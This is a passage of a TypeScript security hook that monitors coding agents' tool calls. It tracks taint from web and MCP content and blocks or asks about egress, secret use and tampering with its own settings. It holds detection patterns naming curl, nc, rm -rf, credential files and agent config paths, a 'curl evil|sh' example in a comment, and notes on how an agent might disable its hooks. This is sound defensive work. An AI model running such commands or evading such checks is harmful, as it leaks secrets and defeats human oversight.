// Coding-agent PreToolUse/PostToolUse hook — port of xtrom_sdk/local/hook.py. One decision engine
// for every supported agent; agents.ts adapts each agent's payload and verdict protocol.
// Shares state, config and audit format with the Python hook (~/.xtrom/local), so either runtime
// honours taint the other recorded.
import { AsyncLocalStorage } from "node:async_hooks";
import { createHash } from "node:crypto";
import {
  appendFileSync, chmodSync, existsSync, linkSync, mkdirSync, readdirSync, readFileSync, renameSync, statSync,
  unlinkSync, utimesSync, writeFileSync,
} from "node:fs";
import { homedir, hostname, userInfo } from "node:os";
import { join, resolve } from "node:path";
import { isMainThread, parentPort, Worker, workerData } from "node:worker_threads";
import {
  decide as engineDecide, defaultPolicy, looksLikeSecret, matchesSecretPattern, originTag, secret, SECRET_RX,
  type Decision, type Policy, type Value, type Verdict,
} from "../enforce.ts";
import { attribution, decisionEvent } from "../reporter.ts";
import { parseWorkspaceMode, resolveWorkspaceMode, type WorkspaceMode } from "../workspace.ts";
import { ensureShipper, spoolEvent } from "./spool.ts";
import { inspectResult } from "../inspect.ts";
import { DEFAULT_AGENT, getAdapter, POST, PRE, type HookOutput } from "./agents.ts";
import { classifyBrowser, type BrowserKind, type BrowserOp } from "./browser.ts";
import { findDestructive, readCommands } from "./destructive.ts";
import { keyLike } from "../key-like.ts";
import { ANYWHERE, judgeLocal, protectedWriteIn } from "./known-local.ts";

export const STATE_TTL_SECONDS = 7 * 24 * 60 * 60;
const MAX_ORIGINS = 64;
const SAFE_ID = /[^A-Za-z0-9_.-]/g;
const OUTBOUND_RE = /(^|[;&|()\s])(curl|wget|nc|netcat|ssh|scp|rsync|ftp|sftp)\b|(^|[;&|()\s])git\s+push\b/i;
// Matched against mcpWords(toolName): camelCase and kebab-case become snake_case first.
const WRITE_MCP_RE = /(^|_)(send|post|create|update|write|delete|remove|publish|push|merge|invite|upload|edit|add|set|put|patch|insert|execute|exec|run|comment|reply|transfer|share|assign|close|approve|submit|deploy|trigger|move|rename|archive|drop|revoke|grant)(_|$)/i;
// A tool that runs what it is given (the gateway's isCodeTool): `zsh`, `run_code`, `evaluate_snippet`. Not when its
// name starts by saying it reads (`get_command_history`).
const CODE_WORDS = new Set(("bash sh zsh shell terminal powershell pwsh cmd command exec eval repl python ipython interpreter jupyter ssh "
  + "script javascript nodejs kubectl").split(" "));
const RUN_WORDS = new Set(["run", "execute", "evaluate"]), RUN_WHAT = new Set(["code", "program", "snippet", "cell"]);
const READ_FIRST = new Set("get list read search describe find show view lookup count".split(" "));

/** Whether an MCP tool's name says it runs what it is given. */
export function codeTool(name: string): boolean {
  const words = mcpWords(name).toLowerCase().split(/[^a-z0-9]+/).filter(Boolean);
  if (!words.length || READ_FIRST.has(words[0])) return false;
  return words.some((w) => CODE_WORDS.has(w)) || (words.some((w) => RUN_WORDS.has(w)) && words.some((w) => RUN_WHAT.has(w)));
}
export const mcpWords = (toolName: string) => toolName.replace(/([a-z0-9])([A-Z])/g, "$1_$2").replaceAll("-", "_");
const DESTRUCTIVE_RE = /(^|[;&|()\s])(rm\s+-[A-Za-z]*[rf]|sudo\b|chmod\b|chown\b|dd\b|mkfs|git\s+(reset\s+--hard|clean\s+-[A-Za-z]*f|push\s+.*--force))/i;
// Context taint gates what can LEAVE the machine or destroy state. Local edits and benign shell stay
// visible in the developer's diff/terminal, so prompting on every one after a web fetch is noise.
const LOCAL_ONLY = new Set(["write_file", "local_shell", "list_dir", "read_file", "agent_tool"]);
const SECRET_PATH_RE = /(~?\/\.ssh\/(id_[A-Za-z0-9_-]+|.*key)|\.env\b|credentials|token|secret)/i;
// In a command or script the bare words are mostly names (`max_tokens`, `secretHint`), so there it takes something that
// holds or returns one: a secret file or directory, a variable, a CLI's print-token command.
const SECRET_REF_RE = /\/\.ssh\/|\bid_(?:rsa|dsa|ecdsa|ed25519)|(?<![A-Za-z0-9_\])}])\.env\b|\.(?:netrc|npmrc|pypirc|pgpass|git-credentials|kube\/config|docker\/config|aws\/)|(?<![A-Za-z0-9_-])credentials(?![A-Za-z0-9_-])|application_default_credentials|\$\{?[A-Za-z0-9_]*(?:token|secret|passw|api_?key|credential)|environ[^\n]{0,40}(?:token|secret|passw|key|credential)|process\.env\b|[A-Za-z0-9_.-]*(?:secret|token|credential|passw)[A-Za-z0-9_-]*\.(?:json|ya?ml|txt|env|toml|pem|key|ini|cfg|csv)\b|\.(?:pem|p12|pfx|keystore)\b|(?<![A-Za-z0-9_-])secrets?\/|\b(?:get|create|describe|list|read)[ \t]+secrets?\b|auth[ \t]+token|access-token|get-secret|secretsmanager|with-decryption|find-(?:generic|internet)-password|get-login-password/i;
// URLs are matched only against precise credential patterns (?api_key=…, AKIA…, ghp_…). The path
// and entropy heuristics run on the rest: a long docs URL is high-entropy, and "tokenizers" in a
// path is not a credential — treating either as a secret denied ordinary WebFetch/curl calls.
const URL_RE = /https?:\/\/[^\s'")\\]+/gi;

// Tamper protection (see hook.py): ~/.xtrom is off-limits to the agent; every supported coding
// agent's hook and permission settings need a human.
const XTROM_HOME_RE = /(^|[^A-Za-z0-9_-])\.xtrom(?![A-Za-z0-9_-])/i;
// The env vars that move or loosen protection. They are only honored with XTROM_DEV_OVERRIDES=1, but
// setting any of them — or the flag itself — is still a protection change, so ask.
const XTROM_ENV_RE = /(?<![A-Za-z0-9_])XTROM_(MODE|LOCAL_HOME|SHIPPER_DISABLE|DEV_OVERRIDES)(?![A-Za-z0-9_])/;
// Shell startup files and persistent-environment commands: where an agent would plant an env var so
// every later agent session inherits it.
const SHELL_STARTUP_RE = new RegExp(
  "(^|[^A-Za-z0-9_-])\\.(bashrc|bash_profile|bash_login|bash_logout|profile|zshrc|zshenv|zprofile|zlogin"
  + "|kshrc|cshrc|tcshrc|envrc)(?![A-Za-z0-9_-])|fish[/\\\\]+config\\.fish|[/\\\\]etc[/\\\\]+(profile|environment"
  + "|zshenv|zshrc|bash\\.bashrc)(?![A-Za-z0-9_-])|profile\\.ps1|launchctl\\s+setenv|\\bsetx\\b", "i");
// Shell can reach a config without spelling its path (`cd ~/.cursor && rm hooks.json`).
const SHELL_AGENT_DIR_RE = /\.(claude|cursor|copilot|codex|gemini|codeium|devin|windsurf)(?![A-Za-z0-9_-])|\.github[/\\]+hooks|\.config[/\\]+devin(?![A-Za-z0-9_-])|github-copilot|gemini-cli|COPILOT_HOME|CODEX_HOME/i;
const SHELL_AGENT_FILE_RE = /(^|[^A-Za-z0-9_-])(settings(\.local)?\.json|managed-settings\.json|hooks(\.json)?|config\.(json|toml)|xtrom\.json)(?![A-Za-z0-9_-])/i;
// Re-running the installer can switch to monitor mode or remove the hooks entirely.
// `connect` can switch the team's reporting off or send this machine's decisions to someone else's console.
const SELF_MANAGE_RE = /(^|[^A-Za-z0-9_-])xtrom[A-Za-z0-9_.-]*[^;&|\n]*\s((un)?install|connect)(?![A-Za-z0-9_-])|xtrom_sdk\.local\.(cli|install)/i;
const AGENT_SETTINGS_RE = new RegExp([
  String.raw`\.claude[/\\]+settings(\.local)?\.json|managed-settings\.json`,
  String.raw`\.cursor[/\\]+hooks\.json|Cursor[/\\]+hooks\.json`,
  String.raw`\.copilot[/\\]+(hooks([/\\]|\b)|settings\.json|config\.json)|\.github[/\\]+hooks([/\\]|\b)|github-copilot[/\\]+policy`,
  String.raw`\.codex[/\\]+(hooks\.json|config\.toml)`,
  String.raw`\.gemini[/\\]+settings\.json|gemini-cli[/\\]+settings\.json`,
  String.raw`\.codeium[/\\]+(windsurf[/\\]+)?hooks\.json|\.(devin|windsurf)[/\\]+hooks\.json|Devin[/\\]+hooks\.json` +
  String.raw`|\.devin[/\\]+(hooks\.v1\.json|config(\.local)?\.json)|(^|[/\\])devin[/\\]+config\.json`,
].join("|"), "i");

/** Assignments in front of a command, for the reporting class below. */
const ENV_PREFIX_RE = /^(\s*[A-Za-z_][A-Za-z0-9_]*=\S*\s+)+/;
const GH_RE = /(^|[;&|()\s])gh\s+\S/i;
/** Fetching someone else's change (`git fetch origin pull/1/head`): its files are outside content once read. */
const OTHERS_CHANGE_RE = /\bgit\b[^;&|\n]*\b(?:fetch|pull)\b[^;&|\n]*[ \t/:+](?:pull|pull-requests|merge-requests|pr|changes)\//i;

/** The call being decided: where its shell runs (`cd '<cwd>' && cd '<dir>' && `, the agent's current folder and the
 *  folders the call names) and the project's folder, which doesn't move when the shell does (see projectRoot). They
 *  are judged with the command, but never become part of it: the secret checks would read a folder's name. */
const SHELL_PLACE = new AsyncLocalStorage<[string, string]>();

/** judgeLocal for the call being decided, where its shell runs: after outside content, a write outside the project
 *  is not local work. */
export function judgeCommand(command: string): "local" | "read" | null {
  const [prefix, start] = SHELL_PLACE.getStore() ?? ["", ""];
  return judgeLocal(prefix + command, start);
}

/** Whether every command in the line is recognised local development work (known-local.ts), wherever it writes: what
 *  a session that has read nothing untrusted runs, and what output marks it. */
export const isKnownLocal = (command: string): boolean =>
  judgeLocal((SHELL_PLACE.getStore() ?? ["", ""])[0] + command, ANYWHERE) === "local";

/** Whether text carries or names a secret. `code`: it is a command or script, so its parts are judged one by one. */
export function secretHint(text: string, code = false): boolean {
  if (matchesSecretPattern(text)) return true;
  const rest = text.replace(URL_RE, " ");
  if (code) return SECRET_REF_RE.test(rest) || keyLike(rest);
  return SECRET_PATH_RE.test(rest) || looksLikeSecret(rest);
}

export type Json = Record<string, unknown>;

export interface LocalPaths { base: string; sessions: string; audit: string; config: string }

// Environment overrides that could weaken or relocate protection (XTROM_LOCAL_HOME, XTROM_MODE=monitor,
// XTROM_SHIPPER_DISABLE) are honored ONLY with this explicit developer flag. The agent runs inside the
// trust boundary and can shape its own environment (shell profiles, agent settings), so the 0600 config
// under ~/.xtrom is authoritative; an env var may only make enforcement stricter.
export const DEV_OVERRIDES_ENV = "XTROM_DEV_OVERRIDES";
export const devOverrides = (): boolean => (process.env[DEV_OVERRIDES_ENV] ?? "").trim() === "1";

export function paths(home?: string): LocalPaths {
  const override = devOverrides() ? process.env.XTROM_LOCAL_HOME : undefined;
  const base = override ? resolve(override.replace(/^~(?=$|\/)/, homedir())) : join(home ?? homedir(), ".xtrom", "local");
  return { base, sessions: join(base, "sessions"), audit: join(base, "audit.jsonl"), config: join(base, "config.json") };
}

function chmodQuiet(p: string, mode: number) {
  try { chmodSync(p, mode); } catch { /* best-effort on non-POSIX filesystems */ }
}

export function ensurePrivateDirs(p: LocalPaths) {
  mkdirSync(p.sessions, { recursive: true });
  chmodQuiet(p.base, 0o700);
  chmodQuiet(p.sessions, 0o700);
}

export function sessionKey(sessionId: string): string {
  const id = sessionId || "unknown";
  const clean = id.replace(SAFE_ID, "-").slice(0, 80).replace(/^[.-]+|[.-]+$/g, "") || "unknown";
  const digest = createHash("sha256").update(id).digest("hex").slice(0, 12);
  return `${clean}-${digest}.json`;
}

export function cleanupStale(p: LocalPaths, now = Date.now() / 1000) {
  if (!existsSync(p.sessions)) return;
  for (const name of readdirSync(p.sessions)) {
    if (!name.endsWith(".json")) continue;
    const f = join(p.sessions, name);
    try {
      if (now - statSync(f).mtimeMs / 1000 > STATE_TTL_SECONDS) unlinkSync(f);
    } catch { /* raced with another hook */ }
  }
}

export interface State { session_id: string; origins: string[]; updated_at: number; corrupt?: boolean; [k: string]: unknown }

function readState(file: string): State {
  const data = JSON.parse(readFileSync(file, "utf8"));
  if (typeof data !== "object" || data === null || Array.isArray(data)) throw new Error("state is not an object");
  const origins = data.origins ?? [];
  if (!Array.isArray(origins) || origins.some((x: unknown) => typeof x !== "string")) throw new Error("invalid origins");
  data.origins = origins.slice(0, MAX_ORIGINS);
  return data as State;
}

export function loadState(sessionId: string, p: LocalPaths): [State, boolean] {
  ensurePrivateDirs(p);
  cleanupStale(p);
  const file = join(p.sessions, sessionKey(sessionId));
  if (!existsSync(file)) return [{ session_id: sessionId, origins: [], updated_at: Date.now() / 1000 }, true];
  try {
    return [readState(file), true];
  } catch {
    return [{ session_id: sessionId, origins: [], updated_at: Date.now() / 1000, corrupt: true }, false];
  }
}

export function saveState(sessionId: string, state: State, p: LocalPaths) {
  ensurePrivateDirs(p);
  const file = join(p.sessions, sessionKey(sessionId));
  // Parallel tool calls run hooks concurrently: merge with what's on disk so no origin is lost.
  try {
    const onDisk = readState(file);
    state.origins = [...new Set([...onDisk.origins, ...state.origins])].slice(0, MAX_ORIGINS);
    if (Array.isArray(onDisk.result_flags) || Array.isArray(state.result_flags)) {
      const all = [...(Array.isArray(onDisk.result_flags) ? onDisk.result_flags : []),
        ...(Array.isArray(state.result_flags) ? state.result_flags : [])].filter((f) => typeof f === "string");
      state.result_flags = [...new Set(all as string[])].sort();
    }
  } catch { /* absent or corrupt — ours wins */ }
  state.updated_at = Date.now() / 1000;
  const tmp = `${file}.${process.pid}.new`;
  writeFileSync(tmp, sortedJson(state), { mode: 0o600 });
  renameSync(tmp, file);
  chmodQuiet(file, 0o600);
}

export type Mode = "monitor" | "enforce";
export type ModeSource = "config" | "default" | "env" | "dev_override" | "env_ignored" | "workspace" | "workspace_stale";

/** The workspace mode the shipper last heard (0600, beside the config, inside the tamper guard). */
export const WORKSPACE_FILE = "workspace.json";

/** Persist the workspace mode from an ingest answer for the hook to apply (atomic, private). */
export function writeWorkspaceMode(p: LocalPaths, wm: WorkspaceMode, now = Date.now()): void {
  // Only the two modes and an ISO-8601 or null expiry reach the file, whatever the answer held.
  if (wm.mode !== "monitor" && wm.mode !== "enforce") return;
  const expires = wm.expires_at === null || (typeof wm.expires_at === "string" && /^[0-9TZ:.+-]{1,40}$/.test(wm.expires_at))
    ? wm.expires_at : undefined;
  if (expires === undefined) return;
  // A stop is kept when `wm` says nothing about it: an answer that didn't verify.
  const stop = wm.held ? wm.stopped === true : stopped(p);
  try {
    const file = join(p.base, WORKSPACE_FILE), tmp = `${file}.${process.pid}.new`;
    // received_at in epoch SECONDS: the Python hook shares this file (~/.xtrom/local) and reads seconds.
    writeFileSync(tmp, JSON.stringify({ mode: wm.mode, expires_at: expires, received_at: now / 1000,
      ...(stop ? { stopped: true } : {}) }), { mode: 0o600 });
    renameSync(tmp, file);
    chmodQuiet(file, 0o600);
  } catch { /* the hook keeps what it had */ }
}

/** Whether the workspace stopped every agent, as last heard. It never goes stale: only a later answer releases it. */
export function stopped(p: LocalPaths): boolean {
  try { return JSON.parse(readFileSync(join(p.base, WORKSPACE_FILE), "utf8"))?.stopped === true; } catch { return false; }
}

/** Drop a stop when the install disconnects from its workspace: nothing could release it afterwards. */
export function forgetStop(p: LocalPaths): void {
  const file = join(p.base, WORKSPACE_FILE);
  try {
    const { stopped: was, ...rest } = JSON.parse(readFileSync(file, "utf8"));
    if (was === undefined) return;
    const tmp = `${file}.${process.pid}.new`;
    writeFileSync(tmp, JSON.stringify(rest), { mode: 0o600 });
    renameSync(tmp, file);
  } catch { /* never heard from a workspace */ }
}

/** Every tool call is refused while the workspace has stopped every agent. */
function stopCheck(toolName: string, toolInput: Json, origins: string[], p: LocalPaths): LocalDecision | null {
  if (!stopped(p)) return null;
  return localDecision("BLOCK", classifyTool(toolName, toolInput)[0], "L0:stopped", "Your security team has stopped "
    + "every agent in this workspace. Nothing is wrong with this call: wait until they release it, then try again.",
    "workspace.stopped", origins);
}

function workspaceDecision(p: LocalPaths, now: number): [Mode, ModeSource] | null {
  let raw: Record<string, unknown>;
  try { raw = JSON.parse(readFileSync(join(p.base, WORKSPACE_FILE), "utf8")); } catch { return null; }
  const wm = raw && typeof raw === "object" ? parseWorkspaceMode({ workspace_mode: raw }) : null;
  if (!wm) return null;
  wm.stopped = raw.stopped === true;
  const at = typeof raw.received_at === "number" ? raw.received_at * 1000 : null;   // seconds on disk
  const [mode, source] = resolveWorkspaceMode("enforce", wm, at, now);
  return [mode, source === "local" ? "workspace" : source];
}

/** [mode, source] the hook enforces in. The workspace mode wins when this install has heard one (source
 *  workspace, or workspace_stale for a monitor too old or past its end → enforce). Otherwise the config
 *  decides; XTROM_MODE=enforce can tighten it, and XTROM_MODE=monitor counts only under
 *  XTROM_DEV_OVERRIDES=1. source: config | default | env (tightened) | dev_override (loosened by the dev
 *  flag) | env_ignored (a refused loosening attempt — a tamper signal surfaced on the heartbeat).
 *  Mirrors state.resolve_mode in the Python SDK. */
export function resolveMode(p: LocalPaths, now = Date.now()): [Mode, ModeSource] {
  const ws = workspaceDecision(p, now);
  if (ws) return ws;
  let cfg: Mode | null = null;
  try {
    const m = String(JSON.parse(readFileSync(p.config, "utf8")).mode ?? "").toLowerCase();
    if (m === "monitor" || m === "enforce") cfg = m;
  } catch { /* no config yet */ }
  const env = (process.env.XTROM_MODE ?? "").trim().toLowerCase();
  if (env === "enforce" && cfg !== "enforce") return ["enforce", "env"];
  if (env === "monitor" && cfg !== "monitor") return devOverrides() ? ["monitor", "dev_override"] : [cfg ?? "enforce", "env_ignored"];
  return [cfg ?? "enforce", cfg ? "config" : "default"];
}

/** The enforced mode (kept for callers that only need the mode). */
export function configMode(p: LocalPaths): Mode {
  return resolveMode(p)[0];
}

function localUser(): string | undefined {
  for (const k of ["LOGNAME", "USER", "LNAME", "USERNAME"]) if (process.env[k]) return process.env[k];
  try { return userInfo().username; } catch { return undefined; }
}

/** This machine as attribution and the local inventory name it: the short host label, made safe. */
export function deviceLabel(): string {
  let host = "";
  try { host = (hostname() || "").split(".", 1)[0]; } catch { /* sandboxed */ }
  return host.replace(SAFE_ID, "-").slice(0, 64).replace(/^[._-]+|[._-]+$/g, "") || "device";
}

export function localAttribution(client = "claude-code") {
  return attribution(localUser(), deviceLabel(), client);
}

/** Deterministic JSON with sorted keys and Python json.dumps separators (", " / ": "). */
export function sortedJson(value: unknown): string {
  const seen = new WeakSet<object>();
  const enc = (v: unknown): string => {
    if (v === null || v === undefined || typeof v === "function" || typeof v === "symbol") return "null";
    if (typeof v === "bigint") return JSON.stringify(v.toString());
    if (typeof v !== "object") return JSON.stringify(v) ?? "null";
    if (seen.has(v)) return JSON.stringify("[circular]");
    seen.add(v);
    try {
      if (Array.isArray(v)) return "[" + v.map(enc).join(", ") + "]";
      const o = v as Json;
      return "{" + Object.keys(o).sort().map((k) => JSON.stringify(k) + ": " + enc(o[k])).join(", ") + "}";
    } finally {
      seen.delete(v);
    }
  };
  return enc(value);
}

function toolText(value: unknown): string {
  try { return sortedJson(value); } catch { return String(value); }
}

function hostFromInput(input: Json): string | null {
  for (const key of ["url", "uri", "endpoint", "host"]) {
    const val = input[key];
    if (typeof val === "string" && val) {
      const m = /^[A-Za-z][A-Za-z0-9+.-]*:\/\/([^/?#]*)/.exec(val);
      return m ? m[1] : val.split("/", 1)[0];
    }
  }
  return null;
}

export function originForEvent(toolName: string, input: Json): string {
  if (toolName === "Bash" || toolName === "PowerShell") {
    const cmd = String(input.command ?? "");
    const m = /https?:\/\/[^\s'")\\]+/i.exec(cmd);
    if (m) {
      const host = /^[A-Za-z][A-Za-z0-9+.-]*:\/\/([^/?#]*)/.exec(m[0])?.[1] || "unknown";
      return `web:${host.slice(0, 48)}`;
    }
    return GH_RE.test(cmd) ? "tool:gh" : "tool:shell-fetch";
  }
  if (toolName === "WebFetch") return `web:${(hostFromInput(input) || "unknown").slice(0, 48)}`;
  if (toolName === "WebSearch") return "web:search";
  const bop = classifyBrowser(toolName, input);
  if (bop?.kind === "navigate" && bop.url) {
    const host = /^[A-Za-z][A-Za-z0-9+.-]*:\/\/([^/?#]*)/.exec(bop.url)?.[1] || "unknown";
    return `web:${host.slice(0, 48)}`;
  }
  if (toolName === "computer") return "browser:computer";
  if (toolName.startsWith("mcp__")) {
    const parts = toolName.split("__");
    return `mcp:${(parts.length > 2 ? parts[1] : "unknown").slice(0, 48)}`;
  }
  return `tool:${toolName}`;
}

/** Tool output that may carry someone else's instructions: web, every MCP server, shell fetches. */
export function isUntrustedSource(toolName: string, input: Json = {}): boolean {
  if (toolName === "WebFetch" || toolName === "WebSearch" || toolName === "computer" || toolName.startsWith("mcp__")) return true;
  if (toolName === "Bash" || toolName === "PowerShell") {
    const cmd = String(input.command ?? "");
    if (toolName === "Bash" && isKnownLocal(cmd)) return false; // `grep curl notes.md` names a fetch, it doesn't make one
    const a = bashAction(cmd);
    return a === "http_fetch" || a === "http_post" || GH_RE.test(cmd) || OTHERS_CHANGE_RE.test(cmd);
  }
  return false;
}

export function bashAction(command: string): string {
  if (/(^|[;&|()\s])git\s+push\b/i.test(command)) return "git_push";
  if (OUTBOUND_RE.test(command)) {
    if (/\b(curl|wget)\b.*\s(-d|--data|--data-raw|--form|-F|--upload-file|-T)\b/i.test(command)) return "http_post";
    return "http_fetch";
  }
  if (DESTRUCTIVE_RE.test(command)) return "local_destructive";
  return "local_shell";
}

// Browser op kind -> engine action (see hook.py). Navigation is an HTTP fetch for the engine.
const BROWSER_ACTION: Record<BrowserKind, string> = {
  observe: "browser_observe", input: "browser_input", interact: "browser_interact", submit: "browser_submit",
  navigate: "http_fetch", exec: "browser_exec", upload: "browser_upload", credentials: "browser_credentials",
};
const BROWSER_NON_SINK = new Set(["browser_observe", "browser_input", "browser_interact"]);
const BROWSER_PENDING = "browser_input_pending";
const PAGE_STORAGE_RE = /document\.cookie|localStorage|sessionStorage|indexedDB|cookieStore/i;

// ── Signal fidelity (reporting only — never changes a verdict). Mirrors hook.py signal_detail. ──
const SHELL_RANK = ["shell.read", "shell.vcs", "shell.build_test", "shell.fs_write", "shell.other"];
const SHELL_FS_WRITE = new Set(["mkdir", "touch", "cp", "mv", "ln"]);
const SHELL_BUILD = new Set(["tsc", "eslint", "prettier", "ruff", "mypy", "black", "pytest", "jest", "vitest", "make"]);
const MCP_VERB_CLASS: Array<[string, string[]]> = [
  ["delete", ["delete", "remove", "drop", "revoke", "archive", "close"]],
  ["send", ["send", "post", "publish", "push", "reply", "comment", "share", "invite", "transfer", "upload"]],
  ["execute", ["execute", "exec", "run", "trigger", "deploy"]],
  ["create", ["create", "add", "insert", "write"]],
  ["update", ["update", "edit", "set", "put", "patch", "rename", "move", "merge", "assign", "approve", "submit", "grant"]],
];
const SERVICE_RX = /^[A-Za-z0-9_.-]{1,48}$/;
const SECRET_TYPES_BY_INDEX = ["aws_key", "aws_key", "github_token", "openai_key", "private_key", "assignment", "db_url"];

const SHELL_BUILD_RUNNERS = new Set(["npm", "pnpm", "yarn", "bun", "cargo", "go", "python", "python3", "node"]);

function shellSegmentClass(seg: string): string {
  const toks = (seg + " ").replace(ENV_PREFIX_RE, "").split(/\s+/).filter(Boolean);
  if (!toks.length) return "shell.read";
  const head = toks[0];
  if (head === "git") return "shell.vcs";
  if (SHELL_BUILD.has(head) || SHELL_BUILD_RUNNERS.has(head)) return "shell.build_test";
  if (SHELL_FS_WRITE.has(head)) return "shell.fs_write";
  return "shell.read";
}

export function shellClass(command: string): string {
  if (isKnownLocal(command)) {
    const classes = (readCommands(command) ?? []).map((c) => shellSegmentClass(c.words.join(" ")));
    return classes.length ? classes.reduce((a, b) => (SHELL_RANK.indexOf(b) > SHELL_RANK.indexOf(a) ? b : a)) : "shell.read";
  }
  const action = bashAction(command);
  if (action === "git_push") return "shell.vcs_push";
  if (action === "http_post" || action === "http_fetch") return "shell.network";
  if (action === "local_destructive") return "shell.destructive";
  return "shell.other";
}

export function signalDetail(toolName: string, input: Json): Json {
  if (toolName === "Bash" || toolName === "PowerShell") {
    const detail = shellClass(String(input.command ?? ""));
    if (detail === "shell.destructive") return { action_detail: detail, sink_class: "destructive" };
    if (detail === "shell.vcs_push" || detail === "shell.network") return { action_detail: detail, sink_class: "egress" };
    return { action_detail: detail };
  }
  const fixed: Record<string, string> = {
    Read: "file.read", Glob: "file.search", Grep: "file.search", Write: "file.write", Edit: "file.edit",
    MultiEdit: "file.edit", NotebookEdit: "file.edit", WebFetch: "web.fetch", WebSearch: "web.search",
  };
  if (Object.hasOwn(fixed, toolName)) return { action_detail: fixed[toolName] };
  const op = classifyBrowser(toolName, input);
  if (op) {
    const out: Json = { action_detail: `browser.${op.kind}` };
    if (op.kind === "credentials") out.sink_class = "credential";
    else if (op.kind === "submit" || op.kind === "upload") out.sink_class = "egress";
    return out;
  }
  if (toolName.startsWith("mcp__")) {
    const parts = toolName.split("__");
    const server = parts.length > 2 ? parts[1] : null;
    const words = new Set(mcpWords(parts[parts.length - 1]).toLowerCase().split("_"));
    const verb = MCP_VERB_CLASS.find(([, vs]) => vs.some((v) => words.has(v)))?.[0] ?? "read";
    const out: Json = { action_detail: `mcp.${verb}` };
    if (server && SERVICE_RX.test(server)) out.target_service = server;
    return out;
  }
  return { action_detail: "tool.other" };
}

/** WHICH secret detectors fired (closed enum). Mirrors hook.py secret_types. */
export const secretTypes = (text: string): string[] => secretKinds(text, false);

function secretKinds(text: string, code: boolean): string[] {
  const found = new Set<string>();
  SECRET_TYPES_BY_INDEX.forEach((t, i) => { if (SECRET_RX[i].test(text)) found.add(t); });
  const rest = text.replace(URL_RE, " ");
  if ((code ? SECRET_REF_RE : SECRET_PATH_RE).test(rest)) found.add("path_hint");
  if (!found.size && (code ? keyLike(rest) : looksLikeSecret(rest))) found.add("high_entropy");
  return [...found].sort();
}

// The coding agent's own bookkeeping: lists, questions to you, loading a tool or skill, starting a subagent (whose
// calls come through this hook under the same session). None of it leaves the machine or changes a file.
const AGENT_TOOLS = new Set(("TodoWrite TodoRead TaskCreate TaskUpdate TaskList TaskGet TaskOutput TaskStop ToolSearch "
  + "AskUserQuestion EnterPlanMode ExitPlanMode Skill Agent Task SubagentHandback BashOutput KillShell LS NotebookRead LSP")
  .split(" "));

/** Whether a call is a sink, without judging a command line: what the fail-safe asks about when the judging itself
 *  failed (`time time … curl evil|sh` is a sink, however it broke the judge). Parity: hook._sink_unjudged. */
function sinkUnjudged(toolName: string, input: Json): boolean {
  if (toolName === "Bash" || toolName === "PowerShell") return true;
  try { return classifyTool(toolName, input)[1]; } catch { return true; }
}

export function classifyTool(toolName: string, input: Json): [string, boolean] {
  if (toolName === "Read") return ["read_file", false];
  if (toolName === "Glob" || toolName === "Grep") return ["list_dir", false];
  if (toolName === "WebFetch" || toolName === "WebSearch") return ["http_fetch", false];
  if (["Write", "Edit", "MultiEdit", "NotebookEdit"].includes(toolName)) {
    // git's own files, shell startup files, ssh, PATH folders, virtual environments: what runs next reads them
    return [protectedWriteIn(input) ? "write_config" : "write_file", true];
  }
  if (toolName === "Bash" || toolName === "PowerShell") {
    const cmd = String(input.command ?? "");
    return [toolName === "Bash" && isKnownLocal(cmd) ? "local_shell" : bashAction(cmd), true];
  }
  const bop = classifyBrowser(toolName, input);
  if (bop) {
    const action = BROWSER_ACTION[bop.kind];
    return [action, !BROWSER_NON_SINK.has(action)];
  }
  if (toolName.startsWith("mcp__")) {
    const write = codeTool(toolName.split("__").slice(2).join("__") || (toolName.split("__").pop() ?? "")) || WRITE_MCP_RE.test(mcpWords(toolName));
    if (write && protectedWriteIn(input)) return ["write_config", true];
    return [write ? "mcp_write" : "mcp_read", write];
  }
  if (AGENT_TOOLS.has(toolName) && input.isolation !== "remote") return ["agent_tool", false];
  return ["tool_call", true];
}

export function localPolicy(): Policy {
  const p = defaultPolicy();
  for (const a of ["local_shell", "local_destructive", "write_file", "write_config", "git_push", "mcp_read", "mcp_write", "tool_call", "agent_tool",
    "execute_shell", "shell_unrecognized", ...Object.values(BROWSER_ACTION)]) p.capabilities.add(a);
  Object.assign(p.sensitivity!, {
    local_shell: 1, local_destructive: 2, write_file: 1, write_config: 2, git_push: 2, mcp_read: 0, mcp_write: 2, tool_call: 2, agent_tool: 0,
    shell_unrecognized: 2, browser_observe: 0, browser_input: 0, browser_interact: 0, browser_submit: 2,
    browser_exec: 2, browser_upload: 2, browser_credentials: 2,
  });
  return p;
}

function inputOf(payload: Json): Json {
  const ti = payload.tool_input;
  return ti && typeof ti === "object" && !Array.isArray(ti) ? (ti as Json) : {};
}

const typedSecret = (t: string, code = false) => matchesSecretPattern(t) || (code ? keyLike(t) : looksLikeSecret(t));

// Content that tries to steer the model taints the session even from a local file (see hook.py
// _STEERING_FLAGS); "truncated" is left out because large local files are routinely truncated.
const STEERING_FLAGS = new Set(["instruction", "hidden_unicode"]);

/** Secrets leaving by routes the engine can't see as egress (see hook.py secret_guard). */
export function secretGuard(toolName: string, input: Json, action: string, origins: string[]): Decision | null {
  const tainted = origins.length > 0;
  if ((toolName === "Bash" || toolName === "PowerShell") && (action === "local_shell" || action === "shell_unrecognized")) {
    const cmd = String(input.command ?? "");
    if (secretHint(cmd, true) && !(toolName === "Bash" && isKnownLocal(cmd))) {
      return localDecision(tainted ? "BLOCK" : "STEP_UP", action, "local:secret",
        "This command uses what looks like a secret and isn't a recognised local developer command, so it may "
        + "send it somewhere" + (tainted ? " after the session read untrusted content." : ". Confirm it's something you asked for."),
        "local.secret_unrecognized_command", origins);
    }
  }
  if (action === "mcp_write" && matchesSecretPattern(toolText(input))) {
    return localDecision(tainted ? "BLOCK" : "STEP_UP", action, "local:secret",
      "This sends what looks like a credential through an MCP tool"
      + (tainted ? " after the session read untrusted content." : ". Confirm it's something you asked for."),
      "local.secret_mcp_write", origins);
  }
  return null;
}

/** Browser checks the engine can't express (see hook.py browser_guard). */
export function browserGuard(op: BrowserOp, origins: string[]): Decision | null {
  if (op.kind === "upload" && op.files.some((f) => secretHint(f))) {
    return localDecision("BLOCK", "browser_upload", "local:browser", "This uploads what looks like a credential "
      + "file to a web page. Xtrom blocks that; upload it yourself if it's really meant to go there.",
      "local.browser_secret_upload", origins);
  }
  if (op.kind === "credentials" || (op.kind === "exec" && op.typed.some((t) => PAGE_STORAGE_RE.test(t)))) {
    return localDecision("STEP_UP", "browser_credentials", "local:browser", "This reads or changes the site's "
      + "cookies or storage, where signed-in sessions live. Confirm it's something you asked for.",
      "local.browser_credentials", origins);
  }
